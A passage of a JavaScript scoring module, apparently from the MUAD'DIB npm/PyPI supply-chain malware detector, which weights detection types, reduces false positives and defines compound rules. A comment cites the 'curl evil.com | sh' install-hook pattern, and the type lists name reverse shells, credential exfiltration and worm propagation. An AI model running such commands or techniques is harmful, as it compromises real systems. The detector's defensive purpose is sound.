/*
 * MUAD'DIB — Supply-chain threat detection for npm & PyPI
 * Copyright (C) 2026 DNSZLSK
 *
 * This program is free software: you can redistribute it and/or modify
 * it under the terms of the GNU Affero General Public License version 3,
 * as published by the Free Software Foundation.
 *
 * This program is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 * GNU Affero General Public License for more details.
 *
 * You should have received a copy of the GNU Affero General Public License
 * along with this program.  If not, see <https://www.gnu.org/licenses/>.
 *
 * SPDX-License-Identifier: AGPL-3.0-only
 */

const { getRule } = require('./rules/index.js');
const { HIGH_CONFIDENCE_MALICE_TYPES, hasStealthObfuscationCompound } = require('./monitor/classify.js');
// v2.10.73 P1: bundle detection helpers — extended bundle path regex + veto check
const { BUNDLE_PATH_RE, hasBundleVetoSignal } = require('./shared/bundle-detect.js');

// ============================================
// SCORING CONSTANTS
// ============================================
// Severity weights for risk score calculation (0-100)
// These values determine the impact of each threat type on the final score.
// Example: 4 CRITICAL threats = 100 (max score), 10 HIGH threats = 100
const SEVERITY_WEIGHTS = {
  // CRITICAL: Threats with immediate impact (active malware, data exfiltration)
  // High weight because a single critical threat justifies immediate action
  CRITICAL: 25,

  // HIGH: Serious threats (dangerous code, known malicious dependencies)
  // 10 HIGH threats reach the maximum score
  HIGH: 10,

  // MEDIUM: Potential threats (suspicious patterns, light obfuscation)
  // Moderate impact, requires investigation but not necessarily malicious
  MEDIUM: 3,

  // LOW: Informational findings, minimal impact on risk score
  LOW: 1
};

// Thresholds for determining the overall risk level
const RISK_THRESHOLDS = {
  CRITICAL: 75,  // >= 75: Immediate action required
  HIGH: 50,      // >= 50: Priority investigation
  MEDIUM: 25     // >= 25: Monitor
  // < 25 && > 0: LOW
  // === 0: SAFE
};

// Maximum score (capped)
const MAX_RISK_SCORE = 100;

// Cap MEDIUM prototype_hook contribution — MEDIUM hooks are framework class extensions
// (Request/Response/App/Router) which are not security risks. Capped at 15 points (5 × MEDIUM weight)
// to limit noise while preserving some signal. CRITICAL and HIGH prototype_hook findings still score normally.
const PROTO_HOOK_MEDIUM_CAP = 15;

// R4: suspicious_dataflow(MEDIUM) is a co-occurrence signal, not a standalone detection.
// Multiple env_read/telemetry distant flows in the same file should not inflate the score.
// Compounds (lifecycle_dataflow) provide the real signal and score separately.
const DATAFLOW_MEDIUM_CAP = 3;

// Confidence-weighted scoring factors (v2.7.10)
// High-confidence detections (eval, IOC, shell injection) score at full weight.
// Medium-confidence heuristics (lifecycle_script, obfuscation, high_entropy) are discounted.
// Low-confidence informational findings (possible_obfuscation, base64_in_script) are heavily discounted.
// Unknown/paranoid rules default to 1.0 (no penalty).
const CONFIDENCE_FACTORS = { high: 1.0, medium: 0.85, low: 0.6 };

function getFindingConfidence(t, rule = getRule(t.type)) {
  if (rule.id?.startsWith('MUADDIB-TRUSTED-') && Object.hasOwn(CONFIDENCE_FACTORS, t.confidence)) {
    return t.confidence;
  }
  return rule.confidence;
}

// Mutable copies for configurable overrides (reset after each scan)
let _severityWeights = { ...SEVERITY_WEIGHTS };
let _riskThresholds = { ...RISK_THRESHOLDS };

/**
 * Apply config overrides to scoring parameters.
 * @param {object} config - validated config from config.js
 */
function applyConfigOverrides(config) {
  if (config.severityWeights) {
    if (config.severityWeights.critical !== undefined) _severityWeights.CRITICAL = config.severityWeights.critical;
    if (config.severityWeights.high !== undefined) _severityWeights.HIGH = config.severityWeights.high;
    if (config.severityWeights.medium !== undefined) _severityWeights.MEDIUM = config.severityWeights.medium;
    if (config.severityWeights.low !== undefined) _severityWeights.LOW = config.severityWeights.low;
  }
  if (config.riskThresholds) {
    if (config.riskThresholds.critical !== undefined) _riskThresholds.CRITICAL = config.riskThresholds.critical;
    if (config.riskThresholds.high !== undefined) _riskThresholds.HIGH = config.riskThresholds.high;
    if (config.riskThresholds.medium !== undefined) _riskThresholds.MEDIUM = config.riskThresholds.medium;
  }
}

/** Reset scoring parameters to defaults (call after each scan to prevent state leak). */
function resetConfigOverrides() {
  _severityWeights = { ...SEVERITY_WEIGHTS };
  _riskThresholds = { ...RISK_THRESHOLDS };
}

/** Get current severity weights (for enrichment in index.js). */
function getSeverityWeights() {
  return _severityWeights;
}

/** Get current risk thresholds (for external consumers). */
function getRiskThresholds() {
  return _riskThresholds;
}

// ============================================
// PER-FILE MAX SCORING (v2.2.11)
// ============================================
// Threat types classified as package-level (not tied to a specific source file).
// These are added to the package score, not grouped by file.
const PACKAGE_LEVEL_TYPES = new Set([
  'lifecycle_script', 'lifecycle_shell_pipe',
  'lifecycle_added_critical', 'lifecycle_added_high', 'lifecycle_modified',
  'known_malicious_package', 'dependency_ioc_match', 'typosquat_detected',
  'shai_hulud_marker', 'suspicious_file',
  'pypi_malicious_package', 'pypi_typosquat_detected',
  'dangerous_api_added_critical', 'dangerous_api_added_high', 'dangerous_api_added_medium',
  'publish_burst', 'dormant_spike', 'rapid_succession',
  'suspicious_maintainer', 'sole_maintainer_change',
  'sandbox_network_activity', 'sandbox_file_changes', 'sandbox_process_spawns',
  'sandbox_canary_exfiltration',
  // Compound scoring rules — package-level co-occurrences
  'lifecycle_typosquat', 'lifecycle_inline_exec', 'lifecycle_remote_require',
  'lifecycle_dataflow', 'lifecycle_dangerous_exec', 'obfuscated_lifecycle_env',
  // RT-C1: dependency boundary-squat family (Axios UNC1069 March 2026)
  'dependency_typosquat', 'dependency_typosquat_require',
  // Blue Team v8: package-level boost signals
  'isolated_suspicious_file', 'deep_suspicious_file',
  // Blue Team v8b: phantom lifecycle scripts
  'lifecycle_missing_script',
  // v2.10.89: Security review compounds
  'lifecycle_newsletter_hijack', 'lifecycle_env_exfil',
  'curl_env_exfil', 'version_99_preinstall',
  // v2.10.94: new package-level type for ltidi chain attack (dep URL on third-party host)
  'external_tarball_dep',
  // intel-triage P1.3: stub-package detector closes ltidi gap (memory project_detection_gap_ltidi_chain)
  'stub_package_external_payload', 'stub_package_external_dep',
  // intel-triage P3.1 family compounds
  'axios_family', 'stub_with_string_ioc',
  // audit DF-C1: emitted when MAX_GRAPH_NODES exceeded so cross-file blind spot is visible in scoring
  'large_package_graph_truncated',
  // audit MR-C1: informational signal that the scan target is a monorepo root (per-workspace scoring TBD)
  'monorepo_detected',
  // Phantom Gyp: binding.gyp command-substitution is a package-level (manifest) finding
  'gyp_command_exec',
  // Phantom Gyp compound (Phase 1b): configure-time <!(node x.js) × malicious invoked file
  'gyp_phantom_exec'
]);

// ============================================
// Hybrid v3 Phase 1: SINGLE-FIRE CRITICAL FLOOR
// ============================================
// Threat types that, when fired at HIGH+ severity, deterministically push the
// package score to a CRITICAL floor — bypassing additive aggregation, FP
// caps, and contextual reductions.
//
// Empirically validated on a 2508-pkg labeled corpus (2332 FP / 176 MW):
// every entry produced 0 FP false-lifts at MIN severity HIGH. The IOC-based
// types are deterministic by construction (equality match against curated
// IOC lists). lifecycle_shell_pipe is the "curl evil.com | sh" pattern in an
// install script — observed 1mw / 0fp.
//
// Rejected during validation (precision data attached):
//   cross_file_dataflow      26fp / 13mw  (67%)
//   reverse_shell            16fp /  3mw  (16%)
//   module_load_bypass        4fp /  1mw  (20%)
//   newsletter_auto_follow    1fp /  1mw  (50%)
//
// Re-evaluate the candidate list when the corpus or rule definitions change.
const SINGLE_FIRE_CRITICAL_TYPES = new Set([
  'known_malicious_hash',
  'known_malicious_package',
  'pypi_malicious_package',
  'shai_hulud_marker',
  'lifecycle_shell_pipe',
  // Phantom Gyp compound (Phase 1b): only fires when the invoked configure-time script
  // is INDEPENDENTLY judged malicious, so it carries the same unambiguous-malware weight
  // as the IOC/hash matches above — FP≈0 by construction justifies the single-fire floor.
  'gyp_phantom_exec',
  // crypto_exfil (COMPOUND-019): harvest + RSA/AES encryption + network to a non-benign
  // dest in the same file (FP≈0 by construction). Floors a lone CRITICAL to 75 so it is
  // not buried at 25 on PyPI, where a single CRITICAL does not stack co-signals the way
  // the npm side does (env_access + credential_regex_harvest + ... → 100).
  'crypto_exfil',
  // install_native_drop_exec (COMPOUND-020): an install hook drops a package-bundled
  // native binary (exec-bit write / chmod +x) and spawns it, with no network fetch
  // (jscrambler@8.14.0). FP≈0 by construction, so it carries the same single-fire weight
  // as the IOC/hash matches and gyp_phantom_exec above — a lone verdict must not be
  // buried at 25 (the loader trips no other rule to stack with).
  'install_native_drop_exec',
  // ioc_string_match (CRITICAL only — see SINGLE_FIRE_TYPE_MIN_RANK below): a curated
  // campaign-unique string / wallet / hash is a deterministic equality match against
  // iocs/string-iocs.yaml. The CRITICAL tier holds the unique artifacts (attacker Ethereum
  // wallets, campaign markers like the NullReceiver 0xa322… dead-drop) — measured 0 matches
  // across 869 benign packages (CLAUDE.md Track E), so flooring a lone match to 75 costs 0 FP.
  // GATED TO CRITICAL: the 10 HIGH string IOCs are deliberately non-unique (getSignaturesForAddress
  // is a real Solana web3.js method, huggingface.co/api/models a legit URL) and must NOT floor —
  // otherwise every Solana/HuggingFace package would false-lift to 75.
  'ioc_string_match',
  // text_payload_as_font_asset (BINSRC-002): a font-extension file whose content is plaintext JS
  // is unambiguous malware — a font is never printable source code (FP≈0 by construction). The
  // lone verdict (the PolinRider .woff2 loader body) must not sit at 25 when it IS the DPRK payload.
  'text_payload_as_font_asset'
]);
const SINGLE_FIRE_CRITICAL_FLOOR = 75;
const SINGLE_FIRE_MIN_SEVERITY_RANK = 2; // HIGH

// MT-1 / PyPI unblock: import-time RCE on PyPI is the lifecycle-equivalent of an
// npm install hook — code that runs at `pip install` time via __init__.py / setup.py.
// PyPI packages emit no `lifecycle_script` (an npm-only signal), so confirmed
// import-time RCE would otherwise be capped at 35 and buried in the benign 25-35
// cluster. These types are emitted ONLY by the Python scanners (python-source.js /
// python-ast-detectors) on .py files and pyproject.toml, so their presence is itself the PyPI signal -
// no ecosystem flag needed, and npm packages are unaffected (they never emit them).
const { PYPI_IMPORT_TIME_RCE_TYPES } = require('./shared/constants.js');

// Track R: the reputation multiplier (applyReputationFactor) may suppress noise on
// mature/popular packages down to ×0.10, but it must never pull a CONFIRMED malice
// detection below the operational alert threshold. Account-takeover of a popular
// package (Shai-Hulud / event-stream shape) is the #1 real-world vector and would
// otherwise inherit the victim package's reputation and be silently dropped.
const REPUTATION_MALICE_FLOOR = 20;
const _SEV_RANK = { LOW: 0, MEDIUM: 1, HIGH: 2, CRITICAL: 3 };
// Per-type tightening of SINGLE_FIRE_MIN_SEVERITY_RANK. A type listed here floors ONLY at or
// above the given rank, overriding the global HIGH gate. ioc_string_match must be CRITICAL: its
// HIGH string IOCs are intentionally non-unique (FP-bearing) and would false-lift benign
// Solana/HuggingFace packages to 75 if the global HIGH gate applied.
const SINGLE_FIRE_TYPE_MIN_RANK = { ioc_string_match: _SEV_RANK.CRITICAL };

/**
 * Classify a threat as package-level or file-level.
 * Package-level: metadata findings (package.json, node_modules, sandbox)
 * File-level: code-level findings in specific source files
 */
function isPackageLevelThreat(threat) {
  if (PACKAGE_LEVEL_TYPES.has(threat.type)) return true;
  if (threat.file === 'package.json') return true;
  if (threat.file && (threat.file.startsWith('node_modules/') || threat.file.startsWith('node_modules\\'))) return true;
  if (threat.file && threat.file.startsWith('[SANDBOX]')) return true;
  return false;
}

/**
 * Compute a risk score for a group of threats using standard weights.
 * Handles prototype_hook MEDIUM cap per group.
 * @param {Array} threats - array of threat objects (after FP reductions)
 * @returns {number} score 0-100
 */
// Hybrid v3 Phase 3: threats tagged with replacedByCompound (their compound has
// fired and represents their score) contribute 0 to the group score. Avoids the
// additive double-count of compound + constituents. Audit 2026-05 SC-C1: the
// previous MUADDIB_COMPOUND_REPLACE env-var gate is removed — the tag posed by
// applyCompoundBoosts is now honored unconditionally.

function computeGroupScore(threats) {
  // Score decay default ON since v2.11.9 (FPR plan Chantier 1). Opt-out: MUADDIB_DECAY=0.
  if (process.env.MUADDIB_DECAY !== '0') return computeGroupScoreDecay(threats);
  let score = 0;
  let protoHookMediumPoints = 0;
  let dataflowMediumPoints = 0;

  for (const t of threats) {
    if (t.replacedByCompound) continue;
    const weight = _severityWeights[t.severity] || 0;
    const factor = CONFIDENCE_FACTORS[getFindingConfidence(t)] || 1.0;

    if (t.type === 'prototype_hook' && t.severity === 'MEDIUM') {
      protoHookMediumPoints += weight * factor;
      continue;
    }
    if (t.type === 'suspicious_dataflow' && t.severity === 'MEDIUM') {
      dataflowMediumPoints += weight * factor;
      continue;
    }

    score += weight * factor;
  }

  score += Math.min(protoHookMediumPoints, PROTO_HOOK_MEDIUM_CAP);
  score += Math.min(dataflowMediumPoints, DATAFLOW_MEDIUM_CAP);
  return Math.min(MAX_RISK_SCORE, Math.round(score));
}

// ============================================
// Hybrid v3 Phase 2: PER-TYPE BOUNDED DECAY
// ============================================
// Replaces additive sum-of-weights with geometric decay per (severity, type)
// pair, then sums distinct buckets. Repetitions of the SAME type within a
// severity bucket get diminishing weight (the second emission counts ~half,
// the third ~quarter…); distinct types each get their own full-weight first
// emission. This rewards diversity (multiple distinct dangerous behaviors)
// and dampens repetition (the same finding scattered across many files —
// the typical FP signature of minified bundles, framework loaders, HTTP
// libraries with multiple credential-parsing paths).
//
// CRITICAL is kept additive — typical malware presents 1-3 CRITICALs and
// dampening them risks dropping detections below the CRITICAL tier.
//
// Per-(severity, type) cap: sev_weight / (1 - α). Default α:
//   HIGH α=0.5 → cap 10 / 0.5 = 20 per type
//   MEDIUM α=0.4 → cap 3 / 0.6 = 5 per type
//   LOW α=0.3 → cap 1 / 0.7 ≈ 1.43 per type
// Special MEDIUM caps (prototype_hook, suspicious_dataflow) survive as
// stricter outside-bucket caps.
// HIGH α=1.0 = additive (no decay) — HIGH threats are already discriminative
// per AUC analysis; capping them risks dropping malware at the 75 boundary.
// Decay applies only to MEDIUM/LOW where pile-up FP signature is dominant
// (minified bundles, framework loaders, HTTP credential parsers).
const DECAY_ALPHA = { HIGH: 1.0, MEDIUM: 0.4, LOW: 0.3 };

function computeGroupScoreDecay(threats) {
  let criticalSum = 0;
  let protoHookMediumPoints = 0;
  let dataflowMediumPoints = 0;
  // Per-(severity, type) array of points. Within each, decay applies.
  // Across types, scores sum.
  const typeBuckets = new Map();

  for (const t of threats) {
    if (t.replacedByCompound) continue;
    const weight = _severityWeights[t.severity] || 0;
    const factor = CONFIDENCE_FACTORS[getFindingConfidence(t)] || 1.0;
    const points = weight * factor;

    if (t.severity === 'CRITICAL') { criticalSum += points; continue; }
    if (t.type === 'prototype_hook' && t.severity === 'MEDIUM') {
      protoHookMediumPoints += points; continue;
    }
    if (t.type === 'suspicious_dataflow' && t.severity === 'MEDIUM') {
      dataflowMediumPoints += points; continue;
    }

    const key = t.severity + '|' + t.type;
    if (!typeBuckets.has(key)) typeBuckets.set(key, []);
    typeBuckets.get(key).push(points);
  }

  let score = criticalSum;
  for (const [key, arr] of typeBuckets) {
    const sev = key.slice(0, key.indexOf('|'));
    const alpha = DECAY_ALPHA[sev] || 0;
    arr.sort((a, b) => b - a);
    let typeScore = 0;
    for (let i = 0; i < arr.length; i++) typeScore += arr[i] * Math.pow(alpha, i);
    score += typeScore;
  }
  score += Math.min(protoHookMediumPoints, PROTO_HOOK_MEDIUM_CAP);
  score += Math.min(dataflowMediumPoints, DATAFLOW_MEDIUM_CAP);
  return Math.min(MAX_RISK_SCORE, Math.round(score));
}

// ============================================
// FP REDUCTION POST-PROCESSING
// ============================================
// Legitimate frameworks produce high volumes of certain threat types that
// malware never does. This function downgrades severity when the count
// exceeds thresholds only seen in legitimate codebases.
const FP_COUNT_THRESHOLDS = {
  dynamic_require: { maxCount: 10, from: 'HIGH', to: 'LOW' },
  // Audit v3 B3: removed `from` constraint (was MEDIUM-only). Frameworks like sinon/superagent/riot
  // use 5+ Function() calls at MEDIUM and HIGH severity for spy/mock/template compilation.
  // Real malware uses 1-2 targeted Function() calls.
  dangerous_call_function: { maxCount: 5, to: 'LOW' },
  require_cache_poison: { maxCount: 3, from: 'CRITICAL', to: 'LOW' },
  // Audit 2026-05 SC-C2: floorEligible: true opts suspicious_dataflow into the
  // dilution floor without adding a `from` constraint (which would block MEDIUM
  // count-threshold downgrades). Restores 1 instance at original severity so an
  // attacker can't dilute real exfil flows by injecting benign data flows.
  suspicious_dataflow: { maxCount: 3, to: 'LOW', floorEligible: true },
  obfuscation_detected: { maxCount: 3, to: 'LOW' },
  module_compile_dynamic: { maxCount: 3, from: 'HIGH', to: 'LOW' },
  module_compile: { maxCount: 3, from: 'HIGH', to: 'LOW' },
  zlib_inflate_eval: { maxCount: 2, from: 'CRITICAL', to: 'LOW' },
  // Build tools (webpack, jest) legitimately use vm.runInThisContext for module evaluation
  vm_code_execution: { maxCount: 3, from: 'HIGH', to: 'LOW' },
  // P4: plugin loaders legitimately use many dynamic imports (webpack, eslint, knex, gatsby)
  dynamic_import: { maxCount: 5, from: 'HIGH', to: 'LOW' },
  // P4: hash algorithms contain bit manipulation that triggers obfuscation heuristics
  js_obfuscation_pattern: { maxCount: 1, from: 'HIGH', to: 'LOW' },
  // P4: bundled credential_tampering from minified alias resolution (jspdf, lerna)
  credential_tampering: { maxCount: 5, to: 'LOW' },
  // B1 FP reduction: bundled code aliases eval/Function (sinon, storybook, vitest)
  // FP fix: also cover HIGH severity (setTimeout+stringBuildVar in minified code)
  dangerous_call_eval: { maxCount: 3, to: 'LOW' },
  // P6: HTTP client libraries (undici, aws-sdk, nodemailer, jsdom) parse Authorization/Bearer headers
  // with 3+ credential regexes. Real harvesters use 1-2 targeted regexes.
  // Audit v3: removed `from` constraint — ALL severity levels downgraded when count > 2.
  // Audit 2026-05 SC-C2: floorEligible: true restores 1 instance at original
  // severity. Without it an attacker injects 3+ benign header regexes (Authorization,
  // Cookie, X-Forwarded-For) and downgrades all real exfil regexes to LOW.
  credential_regex_harvest: { maxCount: 2, to: 'LOW', floorEligible: true },
  // P7→Audit v3: Config frameworks (pm2, nx, dotenv, aws-sdk, oclif) read 5+ env vars — not credential theft.
  // Real stealers access 1-4 targeted env vars. Count >4 = config loader pattern.
  // Lowered from 10→4 for better FP reduction. B5 network_sink_immunity protects genuine exfiltration.
  env_access: { maxCount: 4, from: 'HIGH', to: 'LOW' },
  // P7: Bundled files with 5+ high-entropy strings are data files, not malware payloads.
  // Real payloads use 1-2 targeted encoded strings. Count >5 = bundled assets/data.
  high_entropy_string: { maxCount: 5, to: 'LOW' },
  // Audit v3: Libraries with >10 prototype modifications are frameworks/protocol implementations,
  // not targeted prototype hooking attacks. Real malware hooks 1-3 specific prototypes.
  prototype_hook: { maxCount: 10, to: 'LOW' },
  // Audit v3 B3: Crypto libraries (node-forge, crypto-js) legitimately use 4+ createDecipher calls.
  // Real malware uses 1-2 targeted decipher operations. Count >3 = crypto library.
  crypto_decipher: { maxCount: 3, from: 'HIGH', to: 'LOW' },
  // Audit v3 B3: HTML template engines (bull, handlebars) have many possible_obfuscation hits
  // from complex string manipulation. Real obfuscation uses intentional encoding, not template patterns.
  possible_obfuscation: { maxCount: 5, to: 'LOW' },
  // Audit v3 B3: Formatter/parser libraries (prettier, svelte) use multiple Unicode variation
  // selectors for character normalization. Real attacks use 1-2 targeted decoders.
  unicode_variation_decoder: { maxCount: 3, to: 'LOW' },
  // Audit v3 B3: State management/reactive frameworks (MobX, Vue, Immer, htmx) use multiple
  // Proxy traps for reactivity/observation. Real data interception uses 1-2 targeted traps.
  proxy_data_intercept: { maxCount: 3, to: 'LOW' },
  // Audit v3 B3: Config/CLI libraries (dotenv, oclif, np) read multiple sensitive env vars
  // as part of their core functionality. Lowered from 10→5 for env_access count threshold.
  // The B5 network_sink_immunity above protects genuine exfiltration scenarios.
  sensitive_string: { maxCount: 5, to: 'LOW' },
  // Audit v3 B3: Template engines (htmx, marko) with many staged_payload hits are using
  // fetch+eval for dynamic content loading, not payload staging. fetch_decrypt_exec (triple
  // signal) remains unaffected. Also in DIST_BUNDLER_ARTIFACT_TYPES for dist/ files.
  staged_payload: { maxCount: 3, to: 'LOW' }
};

// Types exempt from dist/ downgrade — IOC matches, lifecycle scripts, and
// high-confidence compound detections are always real even in dist/ files
const DIST_EXEMPT_TYPES = new Set([
  'ioc_match', 'known_malicious_package', 'pypi_malicious_package', 'shai_hulud_marker',
  'ioc_string_match', 'anti_forensic_xor_autodelete', 'anti_forensic_partial',
  'lifecycle_script', 'lifecycle_shell_pipe',
  'lifecycle_added_critical', 'lifecycle_added_high', 'lifecycle_modified',
  // Compound detections — require multiple correlated signals, not single-pattern FPs
  'zlib_inflate_eval',        // zlib + base64 + eval (event-stream pattern)
  'fetch_decrypt_exec',       // fetch + decrypt + eval (steganographic chain)
  'download_exec_binary',     // download + chmod + exec (binary dropper)
  'cross_file_dataflow',      // credential read → network exfil across files
  'staged_eval_decode',       // eval(atob(...)) (explicit payload staging)
  'reverse_shell',            // net.Socket + connect + pipe (always malicious)
  // detached_credential_exfil removed from DIST_EXEMPT: in dist/ files, co-occurrence of
  // detached_process + env_access + network is coincidental bundler aggregation.
  // Kept in REACHABILITY_EXEMPT_TYPES (lifecycle invocation is valid).
  'node_modules_write',       // writeFile to node_modules/ (worm propagation)
  'npm_publish_worm',         // exec("npm publish") (worm propagation)
  'curl_env_exfil',           // curl/wget env exfil in lifecycle (always malicious)
  'function_constructor_require', // new Function.constructor("require") (always malicious)
  'self_destruct_eval',       // dynamic exec + unlink __filename (csec anti-forensics)
  'function_runtime_args',    // new Function('require','__dirname','__filename',...) + obfuscation (csec)
  'external_tarball_dep',     // dep URL tarball on third-party host (ltidi chain)
  // Dangerous shell commands in dist/ are real threats, never bundler output
  'dangerous_exec',
  // Compound scoring rules — co-occurrence signals, never FP
  'crypto_staged_payload', 'lifecycle_typosquat',
  'lifecycle_inline_exec', 'lifecycle_remote_require',
  'lifecycle_file_exec',  // B6: lifecycle → malicious file compound
  'lifecycle_dataflow', 'lifecycle_dangerous_exec', 'obfuscated_lifecycle_env',
  // RT-C1: Boundary-squat compound is never coincidental (dep declared AND require()d)
  'dependency_typosquat_require',
  // BINSRC-001: a binary file disguised as .js SPECIFICALLY hides in dist/ (that is why the
  // scanner descends there). The dist/ downgrade assumes benign bundler output — a genuinely
  // binary file never is, so it must never be reduced.
  'binary_masquerading_as_source',
  // BINSRC-002: a font-extension file whose content is plaintext JS is never benign bundler
  // output — a font is binary by definition. PolinRider drops it in public/fonts/ (and could in
  // dist/); the dist/ downgrade must never reduce it.
  'text_payload_as_font_asset'
  // P6: remote_code_load and proxy_data_intercept removed — in bundled dist/ files,
  // fetch + eval co-occurrence is coincidental (bundler combines HTTP client + template compilation).
  // fetch_decrypt_exec (fetch+decrypt+eval triple) remains exempt — never coincidental.
]);

// Regex matching dist/build/out/output/minified/bundled file paths.
// P7: added out/ and output/ — common build output directories (esbuild, custom build scripts)
// v2.10.73 P1: DIST_FILE_RE is kept as the narrow legacy regex for backwards compat
// with existing call sites (other rules reference it). The EXTENDED bundle match is
// done via BUNDLE_PATH_RE from src/shared/bundle-detect.js — used in the new gate below.
// BUNDLE_PATH_RE covers: .umd.js, .esm.js, .es.js, .common.js, .max.js, hash chunks,
// fesm*/, browser/, assets/, chunks/, _app/, lib/bundled/.
const DIST_FILE_RE = /(?:^|[/\\])(?:dist|build|out|output)[/\\]|\.min\.js$|\.bundle\.js$/i;

// Bundler artifact types: get two-notch downgrade in dist/ files (CRITICAL→MEDIUM, HIGH→LOW).
// These are individual pattern signals that bundlers routinely produce (eval for globalThis,
// dynamic require for code-splitting, minification obfuscation, etc.)
const DIST_BUNDLER_ARTIFACT_TYPES = new Set([
  'dangerous_call_eval', 'dangerous_call_function',
  'dynamic_require', 'dynamic_import',
  'obfuscation_detected', 'high_entropy_string', 'possible_obfuscation',
  'js_obfuscation_pattern', 'vm_code_execution',
  'module_compile', 'module_compile_dynamic', 'unicode_variation_decoder',
  // P7: env_access in dist/ is bundled SDK config reading, not credential theft
  'env_access',
  // P8: Proxy traps in dist/ are state management frameworks (MobX, Vue reactivity, Immer),
  // not malicious data interception. Two-notch downgrade (CRITICAL→MEDIUM, HIGH→LOW).
  'proxy_data_intercept',
  // P9: fetch+eval in dist/ is Vite/Webpack code splitting (lazy chunk loading),
  // not remote code execution. Two-notch downgrade (CRITICAL→MEDIUM, HIGH→LOW).
  'remote_code_load',
  // P10: In dist/ bundles, binary file refs + crypto are coincidental bundler aggregation
  // (webpack bundles crypto utils alongside image processing). Real steganographic attacks
  // (flatmap-stream) have these at package root, not dist/. Compound (crypto_staged_payload)
  // is in DIST_EXEMPT_TYPES so the overall signal is preserved when truly malicious.
  'staged_binary_payload', 'crypto_decipher',
  // Audit v3 B3: staged_payload (fetch+eval) in dist/ is code splitting / lazy loading,
  // not malicious payload staging. fetch_decrypt_exec remains exempt (triple signal).
  'staged_payload'
  // v2.10.73 P1: credential_regex_harvest, suspicious_dataflow, string_mutation_obfuscation
  // are NOT added here (kept in the one-notch path) — existing scoring-hardening tests
  // (FP-P7 etc.) require these to receive a single-notch downgrade to stay visible as
  // MEDIUM in bundles. The real benefit for these types comes from the extended
  // BUNDLE_PATH_RE (src/shared/bundle-detect.js) which now matches .umd/.esm/.es/.common/
  // .max suffixes, fesm*/, browser/, assets/, chunks/, hash-suffixed chunks — paths
  // where the old narrow DIST_FILE_RE missed the bundle files entirely. One-notch
  // downgrade on a broader set of bundle paths is enough to bring FP clusters under
  // the webhook threshold without compromising true positive detection.
]);

// Types exempt from reachability downgrade — IOC matches, lifecycle, and package-level types.
// NOTE: Uses the base IOC/lifecycle exempt set, NOT full DIST_EXEMPT_TYPES.
// Compound detections (zlib_inflate_eval, staged_eval_decode, etc.) should still be
// downgraded if the file is truly unreachable, since unreachable code cannot execute.
const REACHABILITY_BASE_EXEMPT = new Set([
  'ioc_match', 'known_malicious_package', 'pypi_malicious_package', 'shai_hulud_marker',
  'ioc_string_match', 'anti_forensic_xor_autodelete', 'anti_forensic_partial',
  'lifecycle_script', 'lifecycle_shell_pipe',
  'lifecycle_added_critical', 'lifecycle_added_high', 'lifecycle_modified'
]);
const REACHABILITY_EXEMPT_TYPES = new Set([
  ...REACHABILITY_BASE_EXEMPT,
  'cross_file_dataflow',
  'typosquat_detected', 'pypi_typosquat_detected',
  'pypi_malicious_package',
  'ai_config_injection', 'ai_config_injection_compound',
  'detached_credential_exfil', // DPRK/Lazarus: invoked via lifecycle, not require/import
  'native_addon_install', // binding.gyp executes during npm install but isn't require()'d
  // Staged loader pattern (chai-* / poxios-chain campaign 2026-05): the malicious
  // file is loaded indirectly (transport.js requires caller.js) and reachability
  // resolution can fail, demoting CRITICAL to LOW. These types are unambiguously
  // malicious — no legitimate code shadows process, calls Function.constructor("require"),
  // or self-destructs after running new Function(...).
  'function_constructor_require',  // AST-086 — Function.constructor("require", body)
  'process_variable_shadow',       // AST-087 — const process = {env:{...}}
  'function_runtime_args',         // AST-090 — new Function('require','__dirname',...)
  'self_destruct_eval',            // AST-089 — dynamic exec + unlink __filename
  // Mini Shai-Hulud campaign (2026-05): env var names reconstructed via
  // String.fromCharCode() to evade static analysis. Structurally unique to malware —
  // no legitimate code reconstructs env var names from character codes. Injected files
  // (router_init.js) are unreachable via require/import but execute via lifecycle hooks
  // or optionalDependencies with prepare scripts.
  'env_charcode_reconstruction',   // AST-018 — fromCharCode + process.env[computed]
  // BINSRC-001: a binary blob disguised as .js is read as bytes, never require()d, so it is
  // always "unreachable" via the import graph — the wrong lens for a non-JS carrier.
  'binary_masquerading_as_source',
  // BINSRC-002: a .woff2/.ttf loader is invoked out-of-band (a tasks.json folderOpen task, or a
  // require() of the font PATH), never through the JS import graph — reachability would wrongly
  // mark the carrier unreachable and downgrade it.
  'text_payload_as_font_asset',
  // Shai-Hulud 2.0 `discussion.yaml` backdoor (GHA-001): a workflow file is never require()d,
  // so the import graph is the wrong lens. In a downloaded package it is an infection trace of
  // the source repository (the worm republishes from infected repositories); in a repository
  // checkout it runs. Measured 2026-11-15: 0 of the 3 242 validation packages carry it.
  'shai_hulud_backdoor'
]);

// Workflow findings (GHA-002..004): full severity only when the scanned tree is a repository
// checkout, whose workflows run as its CI. In a downloaded package they are inert for the
// consumer and keep the unreachable downgrade (15 / 7 packages of the validation sample carry
// workflow_injection / unpinned_action_in_risky_workflow, all downloaded packages).
// unpinned_action (a mutable tag) is a hygiene finding, emitted LOW by the scanner: left out.
const REPOSITORY_WORKFLOW_TYPES = new Set([
  'workflow_pwn_request', 'workflow_injection', 'workflow_secrets_dump',
  'unpinned_action_in_risky_workflow', 'workflow_context_to_action_input'
]);

// ============================================
// COMPOUND SCORING RULES (v2.9.2)
// ============================================
// Co-occurrences of threat types that NEVER appear in benign packages.
// Applied AFTER FP reductions to recover signals that were individually downgraded.
// Each compound injects a new CRITICAL threat when all required types are present.
const SCORING_COMPOUNDS = [
  {
    type: 'crypto_staged_payload',
    requires: ['staged_binary_payload', 'crypto_decipher'],
    severity: 'CRITICAL',
    message: 'Binary file reference + crypto decryption — steganographic payload chain (scoring compound).',
    fileFrom: 'staged_binary_payload',
    sameFile: true // Real steganographic attacks (flatmap-stream) have crypto+binary in the SAME file
  },
  {
    type: 'lifecycle_typosquat',
    requires: ['lifecycle_script', 'typosquat_detected'],
    severity: 'CRITICAL',
    message: 'Lifecycle hook on typosquat package — dependency confusion attack vector (scoring compound).',
    fileFrom: 'typosquat_detected'
  },
  {
    // 2026-06-19 detection-gap (GHSA-2026 misses): a repdigit "win-semver" version
    // (version_99_preinstall: major 99/999/9999) + an install lifecycle hook is the full
    // dependency-confusion RCE chain. version_99_preinstall alone is HIGH (10), below the
    // 20 alert threshold, so these scored ~13 and were missed (e.g. @doaction/* @99.99.99).
